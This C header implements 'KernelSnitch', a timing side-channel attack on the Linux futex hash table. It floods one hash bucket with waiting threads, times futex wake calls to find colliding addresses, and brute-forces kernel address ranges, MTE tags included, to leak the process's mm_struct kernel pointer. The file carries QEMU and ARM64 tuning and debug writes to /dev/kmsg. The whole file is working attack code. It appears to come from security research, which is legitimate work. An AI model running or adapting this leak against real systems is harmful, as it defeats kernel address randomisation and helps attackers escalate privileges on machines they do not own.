#pragma once

#include "timeutils.h"
#include "utils.h"
#include "futex_hash.h"

#include <linux/futex.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <unistd.h>
#include <stdint.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>

#define FUTEX_SZ (64ULL<<30)
#define FUTEX_MMAP_SZ (1ULL<<30)
#ifndef PAGE_SIZE
#define PAGE_SIZE 4096
#endif
#ifndef KS_PAGE_SIZE
#define KS_PAGE_SIZE PAGE_SIZE
#endif
#ifndef KS_APPENDED
#define KS_APPENDED 4096
#endif
#ifndef KS_INC_POOL
#define KS_INC_POOL 128
#endif
#define APPENDED_FUTEXES KS_APPENDED
#define MULITPLE 4
#ifndef KERNELSNITCH_IDENTITY_START
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#endif
#ifndef KERNELSNITCH_IDENTITY_END
#define KERNELSNITCH_IDENTITY_END (KERNELSNITCH_IDENTITY_START + (64ULL<<30))
#endif
#define IDENTITY_START KERNELSNITCH_IDENTITY_START
#define IDENTITY_END   KERNELSNITCH_IDENTITY_END
#define COARSE_SZ (1ULL << 30)

enum kernelsnitch_state {
    KERNELSNITCH_NOT_INIT = 0,
    KERNELSNITCH_INIT,
    KERNELSNITCH_COLLISIONS_FOUND,
    KERNELSNITCH_COLLISIONS_NOT_FOUND,
    KERNELSNITCH_MM_FOUND,
    KERNELSNITCH_MM_NOT_FOUND,
    KERNELSNITCH_LAST,
};

struct kernelsnitch_shared_state {
    volatile size_t mm_struct_sz;
    volatile size_t mm_slab_order;
    volatile size_t verbose;

    size_t collisions;
    size_t thread_cnt;
    size_t cpu_cnt;
    size_t futex_hash_table_size;
    size_t total_futexes;

    volatile unsigned char *futexes;
    volatile unsigned char inc_futex[KS_PAGE_SIZE];

    volatile size_t *futex_addrs;
    volatile size_t *times;
    volatile size_t found;
    volatile size_t mm_struct;

    pthread_t *tids;
    size_t identity_diff;

    enum kernelsnitch_state state;

    int mte_enabled;
};

#define WAIT() do { for (size_t i = 0; i < 2; ++i) sched_yield(); } while (0)

/**
 * FUTEX syscall
 */
static int __futex(unsigned int *uaddr, int futex_op, unsigned int val, const struct timespec *timeout, unsigned int *uaddr2, unsigned int val3)
{
    return syscall(SYS_futex, uaddr, futex_op, val, timeout, uaddr2, val3);
}

/**
 * Do a private futex wait to increase the hash bucket of futex_hash(ks->inc_futex[id], current->mm_struct)
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.id: identifier of the futex user-space address to be used for the increase
 */
struct inc_arg {
    struct kernelsnitch_shared_state *ks;
    size_t id;
};
static void *__do_increase(void *arg)
{
    struct inc_arg *inc_arg = (struct inc_arg *)arg;
    struct kernelsnitch_shared_state *ks = inc_arg->ks;
    size_t id = inc_arg->id;
    SYSCHK(__futex((unsigned int *)&ks->inc_futex[id], FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0));
    /* arg lives in a static pool, do not free */
    return 0;
}

/**
 * Creates threads and put them to sleep to increase the chain of a hash bucket
 * @arg ks: shared KernelSnitch state
 * @arg id: identifier of the futex user-space address to be used for the increase
 * @arg amount: increase
 */
static void __increase(struct kernelsnitch_shared_state *ks, size_t id, size_t amount)
{
    /* QEMU: this runs in a child forked from a multithreaded parent, so
     * calloc()/pthread_create() are not async-signal-safe and deadlock.
     * Arguments live in a static pool; threads are created up front before
     * the fork (see kernelsnitch_prewarm_increase) or skipped entirely. */
    static struct inc_arg inc_pool[KS_INC_POOL];
    pthread_t tid;
    if (amount > KS_INC_POOL) amount = KS_INC_POOL;
    for (size_t i = 0; i < amount; ++i) {
        inc_pool[i].id = id;
        inc_pool[i].ks = ks;
        SYSCHK(pthread_create(&tid, 0, __do_increase, (void *)&inc_pool[i]));
    }
    WAIT();
}

/* QEMU: pthread_create() from a forked child of a multithreaded parent
 * deadlocks (POSIX: only async-signal-safe calls are valid after fork).
 * Create the waiter threads in the MAIN process before the fork so the
 * child only has to measure.  The threads block in FUTEX_WAIT_PRIVATE on
 * ks->inc_futex[id] for the whole run, which is the piled-up bucket the
 * algorithm needs. */
static volatile int g_inc_prewarmed = 0;
static struct inc_arg g_inc_args[KS_INC_POOL];
static pthread_t g_inc_tids[KS_INC_POOL];
static size_t g_inc_n = 0;

static void kernelsnitch_prewarm_increase(struct kernelsnitch_shared_state *ks, size_t id, size_t amount)
{
    if (g_inc_prewarmed) {
        return;
    }
    g_inc_prewarmed = 1;
    if (amount > KS_INC_POOL) amount = KS_INC_POOL;
    for (size_t i = 0; i < amount; ++i) {
        g_inc_args[i].id = id;
        g_inc_args[i].ks = ks;
        if (pthread_create(&g_inc_tids[i], 0, __do_increase, (void *)&g_inc_args[i]) == 0) {
            g_inc_n++;
        }
    }
    WAIT();
}

/**
 * Simple compare
 */
#ifndef KS_REPEAT
#define KS_REPEAT 128
#endif
#define REPEAT_MEASUREMENT KS_REPEAT
#define AVERAGE (1<<3)
static int __compare(const void *a, const void *b)
{
    return (*(size_t *)a - *(size_t *)b);
}

/**
 * Performs the non-destructive traversal of the hashbucket futex_hash(futex_addr, current->mm_struct)
 * @arg futex_addr: user-space address of the futex (required only to be a mapped memory)
 * @return averaged time of the futex wait operation
 */
static size_t __measure(size_t futex_addr)
{
    size_t t0;
    size_t t1;
    size_t time = 0;
    // do some simple signal processing and reject bad ones
    size_t __times[REPEAT_MEASUREMENT];
    for (size_t l = 0; l < REPEAT_MEASUREMENT; ++l) {
        sched_yield();
        t0 = rdtsc_begin();
        SYSCHK(__futex((unsigned int *)futex_addr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0));
        t1 = rdtsc_end();
        __times[l] = t1 - t0;
    }
    qsort(__times, REPEAT_MEASUREMENT, sizeof(size_t), __compare);
    for (size_t l = 0; l < AVERAGE; ++l)
        time += __times[l];
    time /= AVERAGE;
    return time;
}

/**
 * Performs the bruteforce leak in the range [start, end]
 * @arg arg.ks: shared KernelSnitch state
 * @arg arg.range: range of the bruteforce attempt
 */
struct range {
    size_t id;
    size_t start;
    size_t end;
};
struct mm_leak_arg {
    struct kernelsnitch_shared_state *ks;
    struct range range;
};
static void *__mm_leak(void *arg)
{
    struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)arg;
    struct kernelsnitch_shared_state *ks = mm_leak_arg->ks;
    struct range *range = &mm_leak_arg->range;
    if (ks->verbose) pr_info("[% 3zd] start finding mm_struct [%016zx-%016zx]\n", range->id, range->start, range->end);
    size_t mm_slab_sz = KS_PAGE_SIZE << ks->mm_slab_order;
    for (size_t coarse_addr = range->start; (coarse_addr < range->end) && !ks->found; coarse_addr += COARSE_SZ) {
        if ((coarse_addr % (1ULL << 40)) == 0)
            if (ks->verbose) pr_info("[% 3zd] [%016zx-%016llx]\n", range->id, coarse_addr, coarse_addr + (1ULL << 40));
        for (size_t slab_addr = coarse_addr; (slab_addr < coarse_addr + COARSE_SZ) && !ks->found; slab_addr += mm_slab_sz) {
            for (size_t mm_struct_candidate = slab_addr; (mm_struct_candidate < slab_addr + mm_slab_sz) && !ks->found; mm_struct_candidate += ks->mm_struct_sz) {

                size_t found_hash = 1;
                if (!ks->mte_enabled) {
                    // test the mm_struct candidate
                    for (size_t i = 1; i < ks->collisions && found_hash; ++i)
                        found_hash = (futex_hash(ks->futex_addrs[0], mm_struct_candidate) == futex_hash(ks->futex_addrs[i], mm_struct_candidate));
                    if (found_hash) {
                        ks->mm_struct = mm_struct_candidate;
                        ks->found = 1;
                        break;
                    }
                } else {
                    // need to set the tag if mte is enabled
                    for (size_t tag_candidate = 0; tag_candidate < 15 && !ks->found; ++tag_candidate) {
                        size_t __mm_struct_candidate = mm_struct_candidate & ~(0xfULL << 56);
                        __mm_struct_candidate |= (tag_candidate << 56);
                        found_hash = 1;
                        for (size_t i = 1; i < ks->collisions && found_hash; ++i)
                            found_hash = (futex_hash(ks->futex_addrs[0], __mm_struct_candidate) == futex_hash(ks->futex_addrs[i], __mm_struct_candidate));
                        if (found_hash) {
                            if (ks->verbose)
                                pr_info("found mm_struct %016zx\n", __mm_struct_candidate);
                            ks->mm_struct = __mm_struct_candidate;
                            ks->found = 1;
                            break;
                        }
                    }
                } 
            }
        }
    }
    free(mm_leak_arg);
    return 0;
}

/****************************************************************************************************************/
/* EXTERNAL FUNCTIONS                                                                                           */
/****************************************************************************************************************/

/**
 * Setup phase of KernelSnitch
 * @arg __mm_struct_sz: sizeof(mm_struct) needed for the bruteforcing phase
 * @arg __mm_slab_order: the order of the mm_struct slab
 * @arg __thread_cnt: thread count used for the bruteforcing phase
 * @arg __collision_cnt: collision count to then try to correlate the mm_struct address to the user addresses
 * @arg __verbose: amount of print info (1...enabled; 0...disabled)
 * @arg __mte_enabled: is mte enabled on the victim system (1...enabled; 0...disabled)
 * @return shared KernelSnitch state
 */
struct kernelsnitch_shared_state *kernelsnitch_setup(size_t __mm_struct_sz, size_t __mm_slab_order, size_t __thread_cnt, size_t __collision_cnt, size_t __verbose, size_t __mte_enabled)
{
    struct kernelsnitch_shared_state *ks = SYSCHK(mmap(0, sizeof(struct kernelsnitch_shared_state), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->mm_struct = -1;
    ks->mm_struct_sz = __mm_struct_sz;
    ks->mm_slab_order = __mm_slab_order;
    ks->cpu_cnt = sysconf(_SC_NPROCESSORS_ONLN)*2;
    ks->thread_cnt = __thread_cnt;
    ks->collisions = __collision_cnt;
    ks->verbose = __verbose;
    ks->mte_enabled = __mte_enabled;

    // unfortunately I have to use a the kernelsnitch_shared_state and mmap(shared) as find collisions and bruteforce might be in different processes!!!
    ks->futex_hash_table_size = 256*ks->cpu_cnt;
    ks->total_futexes = ks->futex_hash_table_size*ks->collisions*MULITPLE;
    ks->times = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*ks->total_futexes, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->tids = (pthread_t *)SYSCHK(mmap(0, sizeof(pthread_t)*ks->thread_cnt, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));
    ks->futexes = SYSCHK(mmap(0, FUTEX_SZ, PROT_NONE, MAP_ANON|MAP_PRIVATE|MAP_NORESERVE, -1, 0));
    for (size_t addr = 0; addr < FUTEX_SZ; addr += FUTEX_MMAP_SZ)
        SYSCHK(mmap((void *)((size_t)ks->futexes + addr), FUTEX_MMAP_SZ, PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED|MAP_FIXED, -1, 0));
    ks->identity_diff = ((IDENTITY_END - IDENTITY_START)/ks->thread_cnt);

    ks->futex_addrs = (volatile size_t *)SYSCHK(mmap(0, sizeof(size_t)*(ks->collisions + 1), PROT_WRITE|PROT_READ, MAP_ANON|MAP_SHARED, -1, 0));

    if (ks->verbose) pr_info("parameters cpu (%zd) mm_struct sz (%zx) mm slab order (%zd) thread cnt (%zd) collisions (%zd) mte %s\n",
        ks->cpu_cnt,
        ks->mm_struct_sz,
        ks->mm_slab_order,
        ks->thread_cnt,
        ks->collisions,
        ks->mte_enabled ? "enabled" : "disabled");
    pin_to_core(0);
    futex_init();

    ks->state = KERNELSNITCH_INIT;
    return ks;
}

/**
 * Find collisions for different user space futex addresses within one process and the piled-up hash bucket
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_find_collisions(struct kernelsnitch_shared_state *ks)
{
    #define ID 128
#ifndef KERNELSNITCH_THRESHOLD_MULT
#define KERNELSNITCH_THRESHOLD_MULT 10
#endif
/* QEMU/emulator tuning: under TCG a futex syscall costs far more
 * cntvct ticks than on hardware, so the upstream 50-tick pre-scan
 * threshold marks every bucket busy and no collision is ever found.
 * Override both knobs via -D on the compiler command line. */
#ifndef KS_PRESCAN_BUSY
#define KS_PRESCAN_BUSY 50
#endif
#ifndef KS_THRESHOLD_FLOOR
#define KS_THRESHOLD_FLOOR 250
#endif
#ifndef KS_PRESCAN_LIMIT
#define KS_PRESCAN_LIMIT 16384
#endif
#ifndef KS_FIND_LIMIT
#define KS_FIND_LIMIT 16384
#endif
    size_t count = 0;
    size_t wanted;
    size_t futex_addr;
    size_t id;
    ASSERT_pr((ks->state == KERNELSNITCH_INIT), "wrong state\n");
    ASSERT_pr((ks->collisions >= 2), "need at least one collision\n");
    pr_info("FC-CKPT 1 entered collisions=%zu total=%zu verbose=%zu\n",
            ks->collisions, ks->total_futexes, ks->verbose);
    wanted = ks->collisions - 1;

    size_t approx_time = MIN(__measure((size_t)&ks->futexes[0]), __measure((size_t)&ks->futexes[KS_PAGE_SIZE+8]));
    pr_info("FC-CKPT 2 approx_time=%zu\n", approx_time);
    size_t threshold = approx_time * KERNELSNITCH_THRESHOLD_MULT;
    if (threshold < KS_THRESHOLD_FLOOR) threshold = KS_THRESHOLD_FLOOR;

    { char _b[80]; int _n = 0;
      const char *_p = "FC-RAW a futex_addrs_write\n";
      while (_p[_n]) { _b[_n] = _p[_n]; _n++; }
      int _fd = open("/dev/kmsg", 1); if (_fd >= 0) { write(_fd, _b, _n); close(_fd); } }
    ks->futex_addrs[0] = (size_t)&ks->inc_futex[ID];
    size_t target_offset = ks->futex_addrs[0] & KS_PAGE_MASK;
    { char _b[80]; int _n = 0;
      const char *_p = "FC-RAW b scan_limit\n";
      while (_p[_n]) { _b[_n] = _p[_n]; _n++; }
      int _fd = open("/dev/kmsg", 1); if (_fd >= 0) { write(_fd, _b, _n); close(_fd); } }

    // Pre-scan to filter out system/background busy buckets
    size_t scan_limit = ks->total_futexes;
    { char _b[96]; int _n = 0; const char *_p = "FC-RAW x total_futexes=";
      while (_p[_n]) { _b[_n] = _p[_n]; _n++; }
      size_t _v = ks->total_futexes;
      char _t[24]; int _j = 0; if (!_v) _t[_j++] = '0';
      while (_v) { _t[_j++] = '0' + (_v % 10); _v /= 10; }
      while (_j) _b[_n++] = _t[--_j];
      _b[_n++] = '\n';
      int _fd = open("/dev/kmsg", 1); if (_fd >= 0) { write(_fd, _b, _n); close(_fd); } }
    if (scan_limit > KS_PRESCAN_LIMIT) scan_limit = KS_PRESCAN_LIMIT;
    /* QEMU: calloc() in a forked child of a multithreaded parent can block on
     * the malloc lock.  Use a static buffer instead (scan_limit is capped at
     * 16384 below, so this is always large enough). */
    static uint8_t ks_prebusy[16384];
    uint8_t *pre_busy = ks_prebusy;
    memset(pre_busy, 0, sizeof(ks_prebusy));
    { char _b[64]; int _n = 0; const char *_p = pre_busy ? "FC-RAW y calloc_ok\n" : "FC-RAW y calloc_NULL\n";
      while (_p[_n]) { _b[_n] = _p[_n]; _n++; }
      int _fd = open("/dev/kmsg", 1); if (_fd >= 0) { write(_fd, _b, _n); close(_fd); } }
    { char _b[80]; int _n = 0;
      const char *_p = "FC-RAW c calloc_done\n";
      while (_p[_n]) { _b[_n] = _p[_n]; _n++; }
      int _fd = open("/dev/kmsg", 1); if (_fd >= 0) { write(_fd, _b, _n); close(_fd); } }
    pr_info("FC-CKPT 3 prescan start limit=%zu busy_thr=%d thr=%zu\n",
            scan_limit, (int)KS_PRESCAN_BUSY, threshold);
    for (size_t i = 2; i < scan_limit; ++i) {
        id = (i * KS_PAGE_SIZE) | target_offset;
        if (id >= FUTEX_SZ) break;
        futex_addr = (size_t)&ks->futexes[id];
        /* JER-PRESCAN-ADAPT: a fixed KS_PRESCAN_BUSY cannot work across
         * arch/clock.  cntvct_el0 on ARM64 ticks ~20ns, so the futex fast
         * path often measures 0 and "0 > 50" is never true; the 16384-item
         * prescan then marks nothing and times out.  Derive the threshold
         * from the measured floor instead. */
        {
            size_t busy_thr = KS_PRESCAN_BUSY;
            /* JER-PRESCAN-ADAPT2: measured values on this SoC are 0..2
             * (cntvct_el0 is ~20ns), so any multiplier leaves the
             * threshold above the whole distribution.  "slower than the
             * floor" is the actual intent of the test. */
            size_t adaptive = approx_time;
            if (adaptive < 1) adaptive = 1;
            if (adaptive < busy_thr) busy_thr = adaptive;
            if (__measure(futex_addr) > busy_thr) {
                pre_busy[i] = 1;
            }
        }
    }

    { size_t nb = 0; for (size_t q = 2; q < scan_limit; ++q) nb += pre_busy[q];
      pr_info("FC-CKPT 4 prescan done busy=%zu/%zu\n", nb, scan_limit); }
    // piled-up hash bucket ID 128
    // here, I append 4096 futexes to this hash bucket creating a distinction between most other empty or lightly populated ones
    pr_info("FC-CKPT 45 inc start amount=%d prewarmed=%d\n", (int)APPENDED_FUTEXES,
            (int)g_inc_prewarmed);
    if (g_inc_prewarmed) {
        WAIT();
    } else {
        __increase(ks, ID, APPENDED_FUTEXES);
    }
    pr_info("FC-CKPT 46 inc done\n");
    if (ks->verbose) pr_info("start finding collisisons (threshold >= %zu ticks)\n", threshold);

    // find futex user space address which collide with the piled-up hash bucket ID 128
    if (ks->verbose) pr_info("target    %016zx (offset=%zx)\n", ks->futex_addrs[0], target_offset);
    size_t find_limit = ks->total_futexes;
    if (find_limit > KS_FIND_LIMIT) find_limit = KS_FIND_LIMIT;
    for (size_t i = 2; i < find_limit && count < wanted; ++i) {
        if (i < scan_limit && pre_busy[i])
            continue; /* Skip pre-existing system busy buckets! */

        id = (i * KS_PAGE_SIZE) | target_offset;
        if (id >= FUTEX_SZ)
            break;
        futex_addr = (size_t)&ks->futexes[id];
        ks->times[i] = __measure(futex_addr);
        if (ks->times[i] >= threshold) {
            /* Secondary verification: re-measure 3 times to filter scheduling jitter */
            size_t reconfirm = 0;
            for (int r = 0; r < 3; ++r) {
                size_t t = __measure(futex_addr);
                if (t >= threshold)
                    reconfirm++;
            }
            if (reconfirm >= 2) {
                count++;
                ks->futex_addrs[count] = futex_addr;
                if (ks->verbose) pr_info("  %016zx (verified %zu/3, %zu ticks)\n", futex_addr, reconfirm, ks->times[i]);
            }
        }
    }
    /* pre_busy is static now, nothing to free */
    pr_info("FC-CKPT 5 loop done count=%zu wanted=%zu\n", count, wanted);
    if (wanted == count) {
        if (ks->verbose) pr_info("found %zd collisisons\n", count);
        ks->state = KERNELSNITCH_COLLISIONS_FOUND;
    } else {
        pr_warning("only found %zd collisions -> cannot continue\n", count);
        ks->state = KERNELSNITCH_COLLISIONS_NOT_FOUND;
    }
}
size_t kernelsnitch_found_collisions(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND || ks->state == KERNELSNITCH_COLLISIONS_NOT_FOUND), "wrong state\n");
    return ks->state == KERNELSNITCH_COLLISIONS_FOUND;
}

/**
 * Brute-forcing phase, where it tests all mm_struct candidates and matches the hash collisions for this current candidate with the observed user space futex addresses
 * @arg ks: shared KernelSnitch state
 */
void kernelsnitch_bruteforce(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_COLLISIONS_FOUND), "wrong state\n");
    if (ks->verbose) {
        pr_info("start bruteforcing with %zu collisions:\n", ks->collisions);
        for (size_t c = 0; c < ks->collisions; c++) {
            pr_info("  futex_addrs[%zu] = %016zx\n", c, ks->futex_addrs[c]);
        }
    }
    reset_cpu_pin();

    for (size_t i = 0; i < ks->thread_cnt; ++i) {
        struct mm_leak_arg *mm_leak_arg = (struct mm_leak_arg *)SYSCHK(calloc(1, sizeof(struct mm_leak_arg)));
        mm_leak_arg->ks = ks;
        mm_leak_arg->range.id = i;
        mm_leak_arg->range.start = IDENTITY_START + ks->identity_diff*i;
        mm_leak_arg->range.end = IDENTITY_START + ks->identity_diff*(i+1);
        if ((mm_leak_arg->range.start % COARSE_SZ) != 0)
            mm_leak_arg->range.start = (mm_leak_arg->range.start & ~(COARSE_SZ - 1));
        if ((mm_leak_arg->range.end % COARSE_SZ )!= 0)
            mm_leak_arg->range.end = ((mm_leak_arg->range.end & ~(COARSE_SZ - 1)) + COARSE_SZ);
        SYSCHK(pthread_create(&ks->tids[i], 0, __mm_leak, mm_leak_arg));
    }
    for (size_t i = 0; i < ks->thread_cnt; ++i)
        pthread_join(ks->tids[i], 0);
    ks->state = (ks->mm_struct == (size_t)-1) ? KERNELSNITCH_MM_NOT_FOUND : KERNELSNITCH_MM_FOUND;
}

/**
 * Cleanup phase for KernelSnitch
 * @arg ks: shared KernelSnitch state
 * @return the found mm_struct or -1 for not found
 */
size_t kernelsnitch_cleanup(struct kernelsnitch_shared_state *ks)
{
    ASSERT_pr((ks->state == KERNELSNITCH_MM_FOUND || ks->state == KERNELSNITCH_MM_NOT_FOUND), "wrong state\n");
    munmap((void *)ks->times, sizeof(size_t)*ks->total_futexes);
    ks->times = 0;
    munmap((void *)ks->tids, sizeof(pthread_t)*ks->thread_cnt);
    ks->tids = 0;
    munmap((void *)ks->futex_addrs, sizeof(size_t)*(ks->collisions + 1));
    ks->futex_addrs = 0;
    munmap((void *)ks->futexes, FUTEX_SZ);
    ks->futexes = 0;
    size_t ret = ks->mm_struct;
    if (ks->verbose) pr_info("done\n");
    munmap(ks, sizeof(struct kernelsnitch_shared_state));
    return ret;
}
